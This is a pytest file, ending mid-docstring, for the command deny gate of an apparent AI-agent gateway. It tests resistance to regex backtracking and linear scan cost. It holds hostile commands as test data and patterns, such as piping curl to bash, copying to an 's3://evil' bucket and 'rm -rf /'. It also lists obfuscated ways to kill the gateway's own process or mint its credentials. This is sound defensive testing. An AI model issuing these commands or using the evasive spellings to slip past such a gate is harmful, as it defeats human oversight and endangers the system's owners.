"""Tests that the deny walk's cost stays bounded on hostile input.

A user regex that would backtrack catastrophically is refused and never run, every built-in that
reaches the regex tier runs, the self-protection floor's keyword gate lets a benign command skip the
descent, the module-flag and nested-payload scans stay linear in token count, a
polynomial-backtracking regex keeps the bounded engine, and the data-consumer guard is charged once
per command and once per frame rather than once per nested payload or per trigger token.
"""

from __future__ import annotations

from collections import Counter

import pytest
from denied_commands_security_helpers import _own_address_probe_stays_local  # noqa: F401
from denied_commands_security_helpers import (
    _NAME,
    _PK,
    _RULE_KILL,
    _RULE_MINT,
    _TOK,
    _denied_by,
    _interpreter_work,
    _linear_work,
    _rule_pattern,
)
from named_cases_helpers import named_cases

from conftest import assert_rejected_without_backtracking
from kiro_crew import security
from kiro_crew.security import _GIT_PUBLISH_RULE_PATTERNS, BUILTIN_DENIED_RULES
from kiro_crew.security import argv_floor as _argv_floor
from kiro_crew.security import deny_gate, is_denied, is_safe_user_regex

# Each test starts with the macOS libc and libproc handle caches unbuilt and puts them
# back after, as every test of the test_denied_commands_security family does (see conftest.py).
pytestmark = pytest.mark.usefixtures("fresh_darwin_libc_handles")


class TestUserRegexReDoSGate:
    """A USER-supplied deny regex is arbitrary; a catastrophic-backtracking
    pattern (``(a+)+$`` …) would freeze the synchronous PreToolUse gate on the
    event loop.  ``is_safe_user_regex`` rejects such patterns at the add
    boundary, and ``_DenyMatcher`` refuses to run an already-stored unsafe
    pattern (defense-in-depth).  Built-ins are ReDoS-safe by construction and
    are unaffected by this gate.

    Nothing here reads a clock. Backtracking happens inside one regex call, where no
    count can see it, and under a regression it does not finish: the worker is killed
    at the suite timeout instead of failing a budget. So each guard asserts what the
    regex engine is HANDED -- nothing at all for a stored catastrophic pattern, never
    the exponential flag run for a built-in -- before any hostile input is evaluated.
    """

    @staticmethod
    def _assert_never_reaches_the_engine(pattern: str) -> None:
        """The matcher ``is_denied`` uses for ``pattern`` is disabled and compiled nothing."""
        from kiro_crew.security import _deny_matcher

        matcher = _deny_matcher(pattern)
        assert matcher._disabled is True, pattern
        assert matcher._whole_re is None and matcher._frag_res == [], pattern

    _CATASTROPHIC = (
        "(a+)+$",
        "(x+x+)+y",
        "(.*a){20}",
        "(a|a)*$",
        "(a*)*",
        "(a+)*",
        "([a-z]+)+",
        r"(\w+\s*)+",
        "(a?)*a{20}",
        "(ab|a)+$",
        "((a)*)*",
        "(.+)+z",
        r"(\d+)+",
    )

    _BENIGN = (
        "rm -rf /tmp/mine",
        "aws s3 cp .* s3://evil",
        "get_secret",
        ".*password.*",
        r"curl .* \| bash",
        "delete-stack",
        "(abc)+",
        "a+b+c+",
        r"[a-z]+\.txt",
        r"\d{3}-\d{4}",
        r"(?:aws|gcloud) .*delete",
        "(cat|dog)food",
    )

    def test_is_safe_user_regex_rejects_catastrophic(self):
        for pat in self._CATASTROPHIC:
            assert not is_safe_user_regex(pat), pat

    def test_wrapped_builtin_flag_run_gets_no_user_regex_exemption(self):
        """A USER regex embedding a built-in flag-run fragment verbatim must not
        inherit the built-in scrub: wrapping the fragment in an outer quantifier
        nests its ``*`` and backtracks catastrophically.  Only a COMPLETE
        built-in pattern is exempt."""
        from kiro_crew.security import (
            _DANGEROUS_AWS_FLAG_RUN,
            _LINEARIZED_AWS_FLAG_RUN,
        )

        for fragment in (_DANGEROUS_AWS_FLAG_RUN, _LINEARIZED_AWS_FLAG_RUN):
            assert not is_safe_user_regex("(?:" + fragment + ")+Z")

    def test_is_safe_user_regex_rejects_malformed(self):
        assert not is_safe_user_regex("(unclosed")
        assert not is_safe_user_regex("[a-")

    def test_is_safe_user_regex_rejects_top_level_alternation(self):
        # A top-level alternation can't be fragment-matched full-length and would
        # fall back to a length-bounded scan, so a padded command could slip a
        # needle past the bound. Reject it at add-time (no built-in has one; a
        # user can split it into separate rules).
        assert not is_safe_user_regex("dangerous-tool|other-tool")
        assert not is_safe_user_regex("rm -rf /|dd if=")
        # A nested (grouped) alternation is fine — it isn't top-level.
        assert is_safe_user_regex("aws (ec2|s3) delete")

    def test_is_safe_user_regex_accepts_benign(self):
        for pat in self._BENIGN:
            assert is_safe_user_regex(pat), pat

    def test_every_builtin_reaching_the_regex_tier_is_safe(self):
        # Every built-in that actually reaches ``_DenyMatcher`` must pass the
        # gate.  The 7 git-publish patterns are the sole exception: they are
        # filtered OUT of the regex tier (``_GIT_PUBLISH_RULE_PATTERNS``) and
        # enforced by the always-on verb-anchored ``_is_git_publish`` floor, so
        # their nested quantified-group-with-alternation shape (structurally
        # ReDoS-prone under naive ``re`` — exactly why they are excluded) never
        # runs through the matcher.
        for rule in BUILTIN_DENIED_RULES:
            if rule.pattern in _GIT_PUBLISH_RULE_PATTERNS:
                continue
            assert is_safe_user_regex(rule.pattern), rule.id

    def test_all_builtins_matchable_without_hanging(self):
        # End-to-end: every built-in matcher runs on hostile flag spam without
        # stalling the gate (the git-publish patterns are filtered by is_denied,
        # the rest are linear). Two halves, since the walk is Python and the
        # matching is the regex engine.
        from kiro_crew.security import _DANGEROUS_AWS_FLAG_RUN, _deny_matcher

        # The engine: the one construct in the catalog that backtracks exponentially
        # on this input is rewritten before anything is compiled. Asserted first, so
        # a regression fails here instead of never returning from the spam below.
        carriers = 0
        for rule in BUILTIN_DENIED_RULES:
            if rule.pattern in _GIT_PUBLISH_RULE_PATTERNS:
                continue
            carriers += _DANGEROUS_AWS_FLAG_RUN in rule.pattern
            matcher = _deny_matcher(rule.pattern)
            assert matcher._disabled is False, rule.id
            for regex in (*matcher._frag_res, matcher._whole_re):
                assert regex is None or _DANGEROUS_AWS_FLAG_RUN not in regex.pattern, rule.id
        assert carriers, "no built-in carries the flag run -- this checks nothing"

        # The walk: the instructions it executes grow linearly with the spam.
        def work_of(flags: int) -> int:
            hostile = "aws " + ("-x " * flags) + "delete-"
            verdicts: "list[str | None]" = []
            work = _interpreter_work(lambda: verdicts.append(is_denied(hostile)))
            # Allowed, so the whole catalog was walked rather than cut short by a deny.
            assert verdicts == [None]
            return work

        sizes = (250, 500, 750)
        is_denied("aws -x delete-")
        work = [work_of(flags) for flags in sizes]
        assert _linear_work(work), f"{work} instructions at {sizes} flags"

    def test_catastrophic_user_regex_does_not_freeze_is_denied(self):
        # REQUIREMENT: a stored catastrophic pattern must be skipped, not run.
        hostile = "a" * 2000 + "!"
        for pat in self._CATASTROPHIC:
            self._assert_never_reaches_the_engine(pat)
            # Disabled (skipped) — it must not match.
            assert is_denied(hostile, denied_regexes=[pat]) is None, pat

    def test_catastrophic_pattern_among_builtins_stays_fast_and_covers(self):
        # Defense-in-depth: a catastrophic user pattern stored ALONGSIDE the
        # built-ins is skipped (no freeze) while the built-ins still enforce.
        regexes = ["(a+)+$", *[r.pattern for r in BUILTIN_DENIED_RULES]]
        self._assert_never_reaches_the_engine(regexes[0])
        assert is_denied("a" * 3000 + "!", denied_regexes=regexes) is None
        # A real destructive command is still denied despite the stored junk.
        assert (
            is_denied("aws ec2 terminate-instances --instance-ids i-1", denied_regexes=regexes)
            is not None
        )

    def test_benign_user_regex_still_enforced(self):
        # A safe user pattern must still be accepted AND enforced end-to-end.
        assert is_safe_user_regex("rm -rf /tmp/mine")
        assert is_denied("rm -rf /tmp/mine now", denied_regexes=["rm -rf /tmp/mine"]) is not None
        assert (
            is_denied("aws s3 cp x s3://evil", denied_regexes=[r"aws s3 cp .* s3://evil"])
            is not None
        )


class TestBuiltinRuleMatcherShape:
    """Every built-in that REACHES the regex tier must actually run.

    ``_DenyMatcher`` disables any pattern ``is_safe_user_regex`` rejects, which
    includes a TOP-LEVEL alternation (``a|b``).  A rule authored that way still
    appears in the catalog and still shows in the posture UI, but matches
    nothing — a self-protection rule would look present while enforcing
    zero.  These assertions make that failure mode loud instead of silent.

    The ``git-publish`` patterns are excluded because they are *intentionally*
    never fed to Python ``re``: ``is_denied`` filters them out
    (``_GIT_PUBLISH_RULE_PATTERNS``) and the always-on verb-anchored
    ``_is_git_publish`` floor enforces that category instead.  The exclusion is
    derived from the live frozenset, not a hardcoded id list, so this test
    tracks that design rather than pinning a snapshot of it.
    """

    @staticmethod
    def _regex_tier_rules():
        return [r for r in BUILTIN_DENIED_RULES if r.pattern not in _GIT_PUBLISH_RULE_PATTERNS]

    def test_every_regex_tier_pattern_is_accepted_by_the_safety_gate(self):
        unsafe = [r.id for r in self._regex_tier_rules() if not is_safe_user_regex(r.pattern)]
        assert unsafe == [], f"these built-ins would be DISABLED at runtime: {unsafe}"

    def test_no_regex_tier_matcher_is_disabled(self):
        from kiro_crew.security import _deny_matcher

        disabled = [r.id for r in self._regex_tier_rules() if _deny_matcher(r.pattern)._disabled]
        assert disabled == [], f"these built-ins match nothing: {disabled}"

    def test_narrowed_rules_use_the_full_input_matcher(self):
        # Both rules were narrowed away from ``.*``-gapped co-occurrence, so each
        # reduces to a single fragment matched with exact ``re.search`` over the
        # WHOLE command — not the length-capped bounded scan.
        from kiro_crew.security import _deny_matcher

        for rule_id in (_RULE_KILL, _RULE_MINT):
            matcher = _deny_matcher(_rule_pattern(rule_id))
            assert not matcher._bounded, rule_id
            assert len(matcher._frag_res) == 1, rule_id

    @pytest.mark.parametrize("rule_id", sorted(security._INTERPRETER_RULE_IDS))
    def test_interpreter_rules_stay_linear_on_one_plain_long_word(self, rule_id):
        # A hex blob is one long run of word characters, which an optional ``\w+\.``
        # in front of the sink names rescans from every start.
        from kiro_crew.security import _deny_matcher

        matcher = _deny_matcher(_rule_pattern(rule_id))

        def reject(text: str) -> None:
            assert not matcher.match(text)

        assert_rejected_without_backtracking(reject, lambda n: "echo " + "a" * n)

    @pytest.mark.parametrize("name", ["spawn", "exec", "create_subprocess_"])
    @pytest.mark.parametrize("rule_id", [_RULE_KILL + "-interpreter", _RULE_MINT + "-argv"])
    def test_interpreter_rules_stay_linear_on_a_word_of_repeated_call_names(self, rule_id, name):
        # Each copy of a call name with an open tail starts a match; the tail must
        # stop at the next copy rather than read the rest of the word every time.
        from kiro_crew.security import _deny_matcher

        matcher = _deny_matcher(_rule_pattern(rule_id))

        def reject(text: str) -> None:
            assert not matcher.match(text)

        assert_rejected_without_backtracking(reject, lambda n: "echo " + name * n)

    @pytest.mark.parametrize(
        "command",
        [
            "node -e 'spawnspawnsync(\"pkill -f kirocrew\")'",
            "node -e 'execexecfilesync(\"pkill -f kirocrew\")'",
            "python -c 'create_subprocess_create_subprocess_shell(\"pkill kirocrew\")'",
            'node -e \'spawnspawn(["kirocrew","token"])\'',
            "node -e 'execspawnexecsync(\"kirocrew token\")'",
        ],
    )
    def test_a_repeated_call_name_still_reaches_its_row(self, command):
        assert is_denied(command)


class TestInterpreterViewIsBuiltOnlyWhenItCanMatch:
    """The interpreter rows also read a copy of the command in which every use of a name
    bound to a quoted literal is replaced by that literal. It is built only when the
    collapsed command holds the text every alternative of those rows spells, so a
    command without it keeps its answer."""

    def test_a_command_without_the_name_builds_no_copy(self, monkeypatch):
        built = []
        real = deny_gate._inline_interpreter_bindings
        monkeypatch.setattr(
            deny_gate, "_inline_interpreter_bindings", lambda t: built.append(t) or real(t)
        )
        cmd = "export A='" + " ".join(["a"] * 3000) + "'; " + "; ".join(["echo hi"] * 450)
        assert is_denied(cmd) is None
        assert built == []

    def test_every_interpreter_row_spells_the_text_the_copy_needs(self):
        # Sound only while every way through both rows spells it as plain characters.
        from re import _parser

        def always_spells(items) -> bool:
            run = ""
            for op, value in items:
                kind = str(op).lower()
                if kind == "literal":
                    run += chr(value)
                    if deny_gate._INTERP_ROW_NEEDS in run:
                        return True
                    continue
                run = ""
                if (
                    (kind == "subpattern" and always_spells(value[-1]))
                    or (kind == "branch" and all(always_spells(alt) for alt in value[1]))
                    or (kind == "max_repeat" and value[0] >= 1 and always_spells(value[2]))
                ):
                    return True
            return False

        patterns = security._INTERPRETER_RULE_PATTERNS
        assert patterns
        for pattern in patterns:
            assert always_spells(_parser.parse(pattern)), pattern


class TestSelfFloorShortCircuit:
    """Perf gate for the self-protection floor.

    The floor predicates tokenize the command and descend every nested shell
    payload, which dominates deny-scan cost on complex bash. The gate
    ``_self_floor_can_fire`` skips that descent when firing is provably
    impossible. Ratcheted on STRUCTURE, never timing: (a) a benign command
    performs ZERO descents; (b) every obfuscated spelling the floor denies
    today still passes the gate, so no bypass window opens.
    """

    def _descent_calls(self, monkeypatch, text: str) -> int:
        from kiro_crew import security

        calls = {"n": 0}
        real = security._self_token_frames

        def spy(t: str):
            calls["n"] += 1
            return real(t)

        monkeypatch.setattr(security, "_self_token_frames", spy)
        security._is_credential_mint(text)
        security._is_self_kill(text)
        return calls["n"]

    def test_benign_command_skips_the_descent_entirely(self, monkeypatch):
        # The 95%+ common case: a tool name plus a path. No self name, no
        # shell machinery — the recursive tokenize-and-descend must not run.
        for benign in (
            "fs_read /workplace/user/project/src/main.py",
            "ls -la /tmp/foo",
            "git status",
            "cat notes.txt",
            "npm run build",
        ):
            assert (
                self._descent_calls(monkeypatch, benign) == 0
            ), f"descent ran for benign input: {benign!r}"

    def test_name_carrying_command_still_descends(self, monkeypatch):
        # A real candidate must reach the full structural scan.
        assert self._descent_calls(monkeypatch, "kirocrew token") >= 1
        assert self._descent_calls(monkeypatch, "pkill -f kirocrew") >= 1

    def test_gate_is_a_necessary_condition_not_a_name_grep(self):
        """Every obfuscated spelling the floor denies must pass the gate.

        Gating on a raw ``_SELF_NAME_RE`` search would be UNSOUND — each input below fires a predicate today while its raw text
        never matches ``kiro[-.]?crew``. The gate must answer True for all of
        them (over-matching is safe; under-matching is a bypass).
        """
        from kiro_crew import security

        for evasive in (
            "python -m kiro_crew token",  # underscored module spelling
            "[k]irocrew token",  # one-char bracket class
            "kiro$()crew token",  # empty command substitution
            "kiro${x:-crew} token",  # parameter default
            'bash -c "\\x6birocrew token"',  # printf hex escape
            'k""iro""crew token',  # empty-string concatenation
            "kiro?rew token",  # glob the shell expands before exec
            "kill $(pgrep -f kirocrew)",  # bare kill via substitution
            "python -c \"exec(__import__('base64').b64decode('x'))\" token",
        ):
            assert security._self_floor_can_fire(
                evasive
            ), f"gate would bypass the floor for {evasive!r}"

    def test_gated_predicates_still_deny_the_obfuscation_corpus(self):
        """End-to-end: the predicates (with the gate in front) keep firing."""
        from kiro_crew import security

        for mint in (
            "[k]irocrew token",
            "kiro$()crew token",
            "kiro${x:-crew} token",
            'bash -c "\\x6birocrew token"',
            'k""iro""crew token',
            "kiro?rew token",
        ):
            assert security._is_credential_mint(mint), f"mint not caught: {mint!r}"
        assert security._is_self_kill("kill $(pgrep -f kirocrew)")
        assert security._is_self_kill("pkill -f kirocrew")

    def test_gate_declines_plain_text_without_machinery(self):
        from kiro_crew import security

        for plain in (
            "ls -la /tmp/foo",
            "git status",
            "grep token app.log",
            "cat /workplace/user/notes.txt",
        ):
            assert not security._self_floor_can_fire(plain), f"gate over-triggered on {plain!r}"

    def test_tilde_expansion_still_reaches_the_floor(self, monkeypatch):
        """``pkill -f ~`` IS a self-kill whenever $HOME lies under the product
        tree: the kill predicates expanduser their targets, so the raw text
        carries neither the self name nor any other machinery character.
        ``~`` must therefore be in the machinery class, or the gate opens a
        real bypass.
        """
        from kiro_crew import security

        # expanduser reads HOME on POSIX but USERPROFILE on Windows — set
        # both so the tilde target resolves under the product tree everywhere.
        monkeypatch.setenv("HOME", "/opt/kiro-crew")
        monkeypatch.setenv("USERPROFILE", "/opt/kiro-crew")
        for kill in ("pkill -f ~", "killall ~", "pkill -f ~/"):
            assert security._self_floor_can_fire(kill), f"gate would bypass the floor for {kill!r}"
        # End-to-end: the gated predicate still denies it.
        assert security._is_self_kill("pkill -f ~")

    def test_quote_glued_dynamic_exec_still_reaches_the_floor(self):
        """Empty-quote glue hides the dynamic-exec verb exactly as it hides the
        name.  ``python -c "ex""ec(...)"`` carries no product name, no machinery
        character, and no *raw* ``exec(`` — the tokenizer removes the quotes before
        the payload is read, so the gate must search the dynamic-exec marker on the
        quote-stripped text too, not only on the raw text.  The gate is a perf short-circuit:
        opening it lets the full scan run, it does not decide the verdict.

        The verdict is NOT a mint: this payload names nothing of the product.
        Denying it on the dynamic-exec shape alone is the reading under which every
        inline ``getattr``/``eval``/``importlib`` one-liner is a credential mint,
        and one ``test_the_true_residual_gap_is_a_name_no_matcher_can_see``
        concedes protects nothing, since ``python /tmp/s.py`` reads the same file
        unhindered.
        """
        from kiro_crew import security

        glued = "ex" + '""' + "ec"
        cmd = f'python -c "{glued}(open(chr(47)).read())"'

        # Precondition: none of the other branches can open the gate for this input,
        # so the test genuinely exercises the stripped dynamic-exec branch.
        assert not security._SELF_FLOOR_NAME_HINT_RE.search(cmd)
        assert not security._SELF_FLOOR_MACHINERY_RE.search(cmd)
        assert not security._INLINE_DYNAMIC_EXEC_RE.search(cmd)

        assert security._self_floor_can_fire(
            cmd
        ), "gate would bypass the floor for quote-glued dynamic exec"
        # The full scan runs and finds no mint surface: allowed.
        assert not security._is_credential_mint(cmd)
        assert security.is_denied(cmd) is None
        # The same glue around a payload that DOES name the surface is still denied.
        reach = f"python -c \"{glued}('import kiro_crew.cli')\""
        assert security._is_credential_mint(reach)


class TestGitTarParallelGuardIsLinear:
    """The git/tar floor's parallel-input guard must stay LINEAR in git-verb count.

    ``_git_tar_read`` loops over every git/tar verb position (``starts``) and tested, per
    position, ``any(map(_is_parallel, command[found:start]))`` -- re-scanning the slice
    from the first verb to this one on every iteration.  A command of ``git status`` then
    thousands of ``git`` words makes ``starts`` O(n) and each scan O(n), so the floor did
    about n^2/2 ``_is_parallel`` calls on the gateway event loop for an ALLOW verdict, a
    repeatable stall.  The first ``parallel`` index at or after ``found`` is now found
    once and the guard is O(1).  The verdict is pinned alongside the cost, since a
    rewrite that changed which verbs enter the parallel branch would change what the
    floor denies.
    """

    @staticmethod
    def _build(n: int) -> str:
        # Many ``git`` verbs in ONE command (no separators), under the char and word
        # caps, so the floor reads every ``start`` rather than refusing the input.
        return "git status " + "git " * n

    def test_the_repeated_git_verb_scan_is_linear(self):
        assert is_denied(self._build(400)) is None  # first-call work is spent here
        sizes = (800, 1600, 2400)

        def work_of(n: int) -> int:
            command = self._build(n)
            verdicts: "list[str | None]" = []
            work = _interpreter_work(lambda: verdicts.append(is_denied(command)))
            assert verdicts == [None], (n, verdicts)  # benign repeated git: ALLOW
            return work

        work = [work_of(n) for n in sizes]
        assert _linear_work(work), f"{work} instructions at sizes {sizes}"

    def test_a_real_self_dial_among_many_git_verbs_is_still_denied(self):
        # The optimization must not drop a refusal: a self-dial after the repeated
        # verbs is still caught, as is a bare one.
        assert is_denied("git status " + "git " * 50 + "clone localhost:x") is not None
        assert is_denied("git clone localhost:x") is not None


class TestSelfModuleIndexIsLinear:
    """The self-protection floor's module-flag scan must stay LINEAR in token count.

    ``_self_module_name_index`` walked forward from an interpreter token to the first
    module flag, normalizing every token it passed.  ``_self_program_index`` called it
    for every python-looking token and ``_matches_self_subcommand`` looped that over all
    tokens, so a command of interpreter words with no module flag among them re-walked
    and re-normalized the whole tail once per word: quadratic, on a floor that runs for
    every command.

    Reaching it needs only one product word anywhere in the text, which is what opens
    the floor's cheap keyword gate (``_self_floor_can_fire``).  Padding alone does NOT
    reproduce it -- ``python ... restart`` leaves that gate shut and the path is linear,
    which is why the shape below carries ``kirocrew``.  Measured on base:
    0.035 s / 0.125 s / 0.490 s / 1.937 s / 7.704 s at 250/500/1000/2000/4000 tokens,
    4x per doubling, against 0.0027 s -> 0.0414 s after -- 186x at 4 000 tokens, and
    the negative-verdict spelling pays the same cost to decide nothing.

    The scan and the normalized forms are computed once per token list.  Both the
    verdicts and the complexity are pinned, since a rewrite that changed which token the
    scan stops at would silently change what the floor denies.
    """

    # Every branch of the scan, with the index it must return for the interpreter at 0.
    SHAPES: "list[tuple[list[str], object]]" = [
        (["python", "-m", "kiro_crew", "restart"], 2),
        (["python", "-mkiro_crew", "restart"], 1),
        # A -m<something-else> is an ordinary interpreter flag: the scan must CONTINUE
        # past it rather than stop, or the real module flag after it is never seen.
        (["python", "-mjson", "-m", "kiro_crew"], 3),
        (["python", "-msomething", "-mkiro_crew"], 2),
        (["python", "-u", "-O", "-m", "kiro_crew"], 4),
        # -m present but the module is not ours, and -m as the final token.
        (["python", "-m", "json"], None),
        (["python", "-m"], None),
        (["python"], None),
        (["python", "-mjson"], None),
        # Quoting and dotted submodules the normalizer resolves.
        (["python", "-m", "'kiro_crew'"], 2),
        (["python", "-m", "kiro_crew.cli"], 2),
    ]

    def test_the_returned_index_is_unchanged(self):
        from kiro_crew import security

        for tokens, expected in self.SHAPES:
            scan = security._self_module_flag_scan(list(tokens))
            assert security._self_module_name_index(list(tokens), 0, scan) == expected, tokens

    def test_a_shared_scan_answers_as_a_fresh_one_does(self):
        """The scan is built once per frame and reused for every token in it, so a
        stale or mismatched table would answer differently from one built for the call.
        Pinned at every interpreter position, since that reuse is the whole optimization.
        """
        from kiro_crew import security

        for tokens, expected in self.SHAPES:
            shared = security._self_module_flag_scan(list(tokens))
            for i in range(len(tokens)):
                fresh = security._self_module_flag_scan(list(tokens))
                assert security._self_module_name_index(
                    list(tokens), i, shared
                ) == security._self_module_name_index(list(tokens), i, fresh), (tokens, i)
            assert security._self_module_name_index(list(tokens), 0, shared) == expected

    def test_the_scan_is_a_required_argument(self):
        """Not optional-with-a-fallback: this is called once per token by a loop over
        those tokens, so a caller able to omit the scan could silently reintroduce the
        quadratic. A type error is the point."""
        import inspect

        from kiro_crew import security

        for fn in (security._self_module_name_index, security._self_program_index):
            param = inspect.signature(fn).parameters["scan"]
            assert param.default is inspect.Parameter.empty, fn.__name__

    def test_the_floor_verdicts_are_unchanged(self):
        from kiro_crew import security

        for text in (
            "kirocrew restart",
            "python -m kiro_crew restart",
            "python -mkiro_crew restart",
            "python -mjson -m kiro_crew restart",
            "python -msomething -m kiro_crew restart",
            "python -u -O -m kiro_crew restart",
            "python -m 'kiro_crew' restart",
            "python -m kiro_crew -v restart",
            "python python -m kiro_crew restart",
        ):
            assert security._is_self_restart(text), text

        for text in (
            "kirocrew doctor",
            "python -m kiro_crew",
            "python restart",
            "python -m pytest test/test_restart.py",
            "echo kirocrew restart",
        ):
            assert not security._is_self_restart(text), text

    def test_the_stop_predicate_matches_the_handling(self):
        from kiro_crew import security

        for token in ("-m", "-mkiro_crew", "-mkiro_crew.cli"):
            assert security._is_self_module_flag(token), token
        # Not a stop: the scan has to keep going past these.
        for token in ("-mjson", "-msomething", "python", "-u", "", "kiro_crew"):
            assert not security._is_self_module_flag(token), token

    def test_the_scan_is_linear_not_quadratic(self, monkeypatch):
        """What makes the scan linear is asserted DETERMINISTICALLY, never on a clock.

        A clock cannot separate this property from the runner: coverage tracing
        multiplies what each executed line costs and a shared host adds its own load,
        so a ratio between two timings and an absolute CPU budget both read the host.
        The linearity is structural, so it is asserted structurally, the same strategy
        as ``test_mid_dotstar_chain_spam_stays_linear``. A regression has to break one
        of these to reintroduce the quadratic:

          1. WORK FOR THE WHOLE CALL IS LINEAR -- the interpreter instructions the call
             executes (``_interpreter_work``) grow by the same amount for each equal
             step in the token count, and that amount stays under a fixed ceiling, so
             a slowdown that is the same for every token fails too. This is the one
             measure that sees cost added OUTSIDE the two counted functions below: a
             per-token walk that inlines its comparisons calls neither of them, and
             still executes instructions. What it cannot see is work inside one C
             call (``"-m" in tokens[i:]``);
          2. PRECOMPUTE ONCE PER FRAME -- ``_self_module_flag_scan`` (the single
             pair of linear passes that replaced the per-interpreter-token re-walk)
             runs exactly once for the frame, however many interpreter tokens the
             frame holds;
          3. WORK PER TOKEN IS CONSTANT -- the ``_normalize_operand`` AND
             ``_is_self_module_flag`` call counts each grow as an exact arithmetic
             progression in the token count (equal size steps produce equal call
             increments). The quadratic this test pins against re-normalized the
             remaining tail once per interpreter token, which makes the increments
             themselves grow with the size and breaks the progression. The flag
             predicate is counted SEPARATELY because a cheaper regression shape
             exists that never re-normalizes: a per-token forward walk over the
             already-precomputed ``scan.norm`` (losing the ``stops`` O(1) jump)
             keeps the normalize count linear, but it must consult the stop
             predicate once per walked token, so that count goes quadratic and
             breaks its progression.
        """
        from kiro_crew import security

        def build(n: int) -> str:
            return " ".join(["python"] * n + ["kirocrew", "restart"])

        sizes = (500, 1000, 1500)

        # (1) Measured BEFORE the counting wrappers below are installed, so their own
        # instructions are not in it. Each input is built outside the measured call,
        # and one unmeasured call on a size not measured warms the path first, so
        # first-call work (imports, compiled patterns) is not read as the scan's. Half
        # the sizes the call counts use: every instruction costs a callback, and the
        # count is exact at any size.
        def work_of(n: int) -> int:
            text = build(n)
            verdicts: "list[bool]" = []
            work = _interpreter_work(lambda: verdicts.append(security._is_self_restart(text)))
            # Reached through the measured call, or the work is counting nothing.
            assert verdicts == [True]
            return work

        security._is_self_restart(build(100))
        work_sizes = tuple(n // 2 for n in sizes)
        work = [work_of(n) for n in work_sizes]
        assert _linear_work(work), (
            f"the call executed {work} instructions at {work_sizes} tokens -- each "
            "token costs more as the command grows, which is a per-token walk over the "
            "rest of the command, wherever in the call it was added"
        )
        # Equal steps cannot see a slowdown that is the same for every token, so what
        # one more token costs is held too, with room for another interpreter version:
        # about 4,300 instructions as measured.
        per_token = (work[2] - work[0]) // (work_sizes[2] - work_sizes[0])
        assert per_token < 20_000, f"each token costs {per_token} instructions"

        real_scan = security._self_module_flag_scan
        real_norm = security._normalize_operand
        real_flag = security._is_self_module_flag
        counts = {"scan": 0, "norm": 0, "flag": 0}

        def counting_scan(tokens: "list[str]") -> "security._SelfModuleScan":
            counts["scan"] += 1
            return real_scan(tokens)

        def counting_norm(token: str) -> str:
            counts["norm"] += 1
            return real_norm(token)

        def counting_flag(tok: str) -> bool:
            counts["flag"] += 1
            return real_flag(tok)

        monkeypatch.setattr(security, "_self_module_flag_scan", counting_scan)
        monkeypatch.setattr(security, "_normalize_operand", counting_norm)
        monkeypatch.setattr(security, "_is_self_module_flag", counting_flag)

        def measured(n: int) -> "tuple[int, int, int]":
            counts["scan"] = counts["norm"] = counts["flag"] = 0
            # The verdict must still be reached THROUGH the instrumented path, or
            # the counts below are counting nothing.
            assert security._is_self_restart(build(n)) is True
            return counts["scan"], counts["norm"], counts["flag"]

        results = [measured(n) for n in sizes]

        # (2) The precompute runs once per frame, independent of the token count.
        for scans, _, _ in results:
            assert scans == 1, (
                f"_self_module_flag_scan ran {scans} times for one frame -- a "
                "per-token caller is the quadratic re-walk the precompute removed"
            )

        # (3) Per-token work is constant: equal size steps, equal call increments,
        # for BOTH instrumented costs (see the docstring for why each has teeth).
        for name, series in (
            ("normalize", [norm for _, norm, _ in results]),
            ("module-flag-predicate", [flag for _, _, flag in results]),
        ):
            assert series[0] > 500, (
                f"the instrument is not observing the path under test -- fewer "
                f"{name} calls than tokens means the scan never saw the frame"
            )
            assert series[1] - series[0] == series[2] - series[1], (
                f"{name} counts {series} are not an arithmetic progression -- the "
                "per-token cost grows with the input, which is the super-linear "
                "re-walk this precompute exists to prevent"
            )

    def test_the_padded_shape_that_does_not_open_the_gate_stays_cheap(self):
        """Pins the reason the reported reproduction did not reproduce: without a
        product word the floor's keyword gate stays shut and nothing is scanned."""
        from kiro_crew import security

        assert not security._self_floor_can_fire("python restart")
        assert security._self_floor_can_fire("python kirocrew")


class TestNestedPayloadExtractionIsLinear:
    """``_nested_shell_payloads`` must stay LINEAR in token count.

    It runs inside the synchronous PreToolUse gate, on every command, through the
    self-protection floor (``_self_token_frames``) and the deny tiers.  Both of its
    scans must not walk forward per program token looking for the first command flag,
    so a command padded with interpreter tokens -- none of which is a flag -- made
    every one of them re-walk the whole tail: quadratic, and measured at 13.2 s for
    16 000 tokens, growing ~4x per doubling.  At that size the gateway's own loop
    watchdog fires and the process exits, so this is a denial of service reachable
    from any agent- or injection-authored command.

    Each scan's first-stop index is precomputed in one backward pass.  The
    payload list is unchanged by construction -- the loops' only exits were that
    first stop token or the end of the list -- and both properties are pinned here:
    the SET, so the transformation cannot silently drop or invent a payload, and the
    COMPLEXITY, so a future edit cannot reintroduce a per-program walk.
    """

    # Every shape the extractor recognises, with the payloads it must produce.
    SHAPES: "list[tuple[list[str], list[str]]]" = [
        (["bash"] * 8 + ["-c", "x"], ["x"] * 8),
        (["bash", "-c", "--", "--", "x"], ["x"]),
        # A ``--`` run that reaches the end of the list yields NOTHING: there is no
        # script token after it.  Worth pinning because the scan still has to traverse
        # the run, so this is the shape whose cost buys no payload at all.
        (["$0"] * 3 + ["-c"] + ["--"] * 3, []),
        (["$0"] * 3 + ["-c"] + ["--"] * 3 + ["x"], ["x"] * 3),
        (["bash", "-c", "--", "x", "--", "y"], ["x"]),
        (["bash", "--", "-c", "x"], ["x"]),
        (["bash", "<<<", "x"], ["x"]),
        (["bash", "<<<x"], ["x"]),
        (["bash<<<x"], ["x"]),
        (["env", "-Sx"], ["x"]),
        (["env", "--split-string=x"], ["x"]),
        (["env", "--split-string", "x"], ["x"]),
        (["eval", "x"], ["x"]),
        (["$SHELL", "-c", "x"], ["x"]),
        (["bash", "-c"], []),
        (["bash", "-c", "--"], []),
        (["a=(rm -rf)", "${a[@]}"], ["rm -rf"]),
        ([], []),
    ]

    def test_the_payload_set_is_unchanged(self):
        from kiro_crew import security

        for tokens, expected in self.SHAPES:
            assert security._nested_shell_payloads(list(tokens)) == expected, tokens

    def test_the_scan_is_linear_not_quadratic(self, monkeypatch):
        """What makes the scan linear is asserted DETERMINISTICALLY, not by timing.

        A timed doubling ratio measures the runner, not the code: on a starved
        shared Windows runner, scheduler noise alone produced a 3.1x ratio against
        the 3x bound and false-redded a PR whose diff never touched this scan --
        the same failure mode already evicted from
        ``TestSelfModuleIndexIsLinear::test_the_scan_is_linear_not_quadratic`` and
        ``test_a_chain_of_glued_redirects_is_linear``, whose structural strategy is
